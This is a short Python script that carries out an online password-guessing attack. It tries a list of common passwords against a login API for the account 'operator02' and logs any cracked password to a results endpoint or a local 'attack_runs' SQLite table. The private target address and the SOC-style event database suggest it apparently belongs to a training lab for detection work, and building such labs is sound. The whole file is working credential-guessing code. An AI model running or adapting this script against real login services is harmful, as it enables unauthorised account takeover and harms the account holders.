import json
import urllib.error
import urllib.request
from pathlib import Path
import sqlite3
from datetime import datetime, timezone

TARGET_BASE = "http://192.168.56.1:8000"
DB_PATH = Path(__file__).resolve().parent / "soc_events.db"
CANDIDATES = ["123456", "admin", "password", "correct-horse", "sunshine"]


def post_json(url: str, payload: dict) -> dict:
    req = urllib.request.Request(
        url,
        data=json.dumps(payload).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=5) as resp:
        return json.loads(resp.read().decode())


def save_local_run(tool_name: str, target_user: str, attempts: int, cracked: str | None, notes: str):
    try:
        post_json(
            f"{TARGET_BASE}/api/runs",
            {
                "tool_name": tool_name,
                "target_user": target_user,
                "attempts": attempts,
                "cracked_password": cracked,
                "notes": notes,
            },
        )
    except urllib.error.URLError:
        with sqlite3.connect(DB_PATH) as conn:
            conn.execute(
                """
                INSERT INTO attack_runs (run_at, tool_name, target_user, attempts, cracked_password, notes)
                VALUES (?, ?, ?, ?, ?, ?)
                """,
                (
                    datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
                    tool_name,
                    target_user,
                    attempts,
                    cracked,
                    notes,
                ),
            )


def run_online_attack(username: str):
    cracked = None
    attempts = 0
    for pw in CANDIDATES:
        attempts += 1
        try:
            body = post_json(f"{TARGET_BASE}/api/login", {"username": username, "password": pw})
            if body.get("authenticated"):
                cracked = pw
                break
        except urllib.error.URLError as exc:
            print(f"[{attempts}] Error trying '{pw}': {exc}")

    save_local_run(
        tool_name="python_auth_script",
        target_user=username,
        attempts=attempts,
        cracked=cracked,
        notes=f"Tested against {TARGET_BASE}/api/login",
    )
    print(f"Target={username} | Attempts={attempts} | Cracked={cracked}")


if __name__ == "__main__":
    run_online_attack("operator02")